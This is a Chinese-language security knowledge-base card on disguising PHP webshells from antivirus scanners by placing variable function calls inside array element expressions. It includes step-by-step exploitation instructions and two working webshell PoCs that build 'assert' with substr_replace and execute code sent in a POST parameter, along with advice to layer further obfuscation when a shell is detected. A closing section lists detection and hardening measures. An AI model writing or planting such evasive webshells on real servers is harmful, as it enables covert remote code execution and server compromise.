---
id: web-php-rce-webshell-array-element-wrapper-call-assert-evasion
title: PHP WebShell 免杀：把变量函数调用塞进数组元素（$b=[''=>$a($_POST['q'])] 与多维数组 array(array('a'=>...))）破坏敏感调用结构匹配
type: scenario
domain: web
path: web/php/rce
technique: php-webshell-array-element-wrapper-call-evasion
tags:
- php
- webshell
- av-bypass
- assert
- array
- obfuscation
cve: []
severity: medium
confidence: low
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1323
  verified_at: '2026-12-16T14:40:36+08:00'
  notes: 已对照原文 0x07 数组节核对：两段 PoC（$b=[''=>$a($_POST['q'])] 与 array(array('a'=>...))）与原文一致，PHP 数组构造求值语义正确；原文为经验总结无截图佐证，confidence=low 标注恰当；已删除指向不存在卡（被 reject 的草稿）的悬空 wikilink；与 string-not-dynamic-call/callback-wrapper/strrot13 等卡机制不同，非重复。
url: /docs/web/php/rce/web-php-rce-webshell-array-element-wrapper-call-assert-evasion/
draft: false
kb_aliases:
- 数组包装免杀
- 数组元素 webshell
- 多维数组 webshell
- 数组表达式调用 assert
---

## 一句话结论

把变量函数调用（如 `$a($_POST['q'])`）放进数组元素表达式里——`$b=[''=>$a($_POST['q'])];` 或套多层 `array($arrayName = array('a' => $b($_POST['q'])))`——PHP 构造数组时仍会求值并执行该调用，但源码中调用被 `[`、`=>`、`array(` 等语法包裹/拉长，对按「函数名+括号+超全局」紧邻结构匹配的静态免杀规则形成干扰；实践中通常与「字符串函数拼函数名」叠加使用。

## 原理

- **数组构造即求值**：PHP 在构造数组字面量时逐一求值各元素表达式，`['a' => $a($_POST['q'])]` 里的 `$a($_POST['q'])` 会先执行并把返回值放进数组值——执行语义与裸调用完全一样，`$b` 只是接住结果。
- **结构失配**：静态查杀的正则通常盯 `assert($_POST[...])` 或 `$x($_POST[...])` 的相邻形态；调用点被数组键 `'' =>` 或 `array(array('a' => ...))` 包裹后，同一行里的 token 序列被插入的方括号/箭头/多层括号打断，规则匹配不到或降级。
- **多维数组再拉长**：外层 `array($arrayName = array('a' => $b($_POST['q'])))` 增加多层嵌套与变量赋值，进一步干扰简单变量代换与行内匹配。
- 该手法只改语法形态，不改变 PHP 语义；作者经验性总结（未附扫描截图），对做 AST/语义分析的引擎效果有限。

## 触发条件

- 已落地 PHP webshell 或存在可控动态执行入口。
- 查杀器以正则/关键字匹配「变量函数调用（含 assert/eval 形态）+ 超全局变量」相邻结构，未做语法树分析。
- PHP 任意版本（assert 字符串断言需 PHP ≤7.0 或 `zend.assertions=1`；通常先用字符串函数拼出 assert 再放进数组）。

## 利用步骤

1. 用字符串函数在运行时拼出 assert 函数名：`$a = substr_replace("assexx","rt",4);`。
2. 把调用放进数组元素：`$b=[''=>$a($_POST['q'])];`（或套多维数组）。
3. 请求 POST `q=phpinfo();` 验证代码执行。
4. 被查杀时再叠加其他变形（→ 特殊字符干扰、回调函数包装、类/魔术方法等）。

## PoC

```php
<?php
$a = substr_replace("assexx","rt",4);
$b = ['' => $a($_POST['q'])];
?>
```

```php
<?php
$b = substr_replace("assexx","rt",4);
$a = array($arrayName = array('a' => $b($_POST['q'])));
?>
```

## 变体与关联

- 变体：数组键用任意字符串/数字、数组值放到赋值/函数实参/返回值位置，形态相同。
- 变体：也可与回调函数（`array_map` 等本身就是数组类函数）组合。
- 关联：[[web-php-rce-webshell-strrot13-explode-class-assert-evasion]]、[[web-php-rce-class-array-map-assert-webshell]]。
- 边界：仅静态干扰；现代查杀并解析 token 流或 AST 时失效；assert 字符串断言受 PHP 版本/`zend.assertions` 限制。

## 检测与防御

- 检测：文件中数组元素内出现 `($_POST`/`($_REQUEST`/`$_GET` 形态的变量函数调用，或 `substr_replace` 等字符串操作拼出短函数名后再调用。
- 防御：查杀器采用语法解析/污点分析而非纯正则；WAF 检测含 `assert`/`system` 等回显的请求。
- 加固：禁用动态执行、上传目录不可执行、最小权限与文件完整性监控。
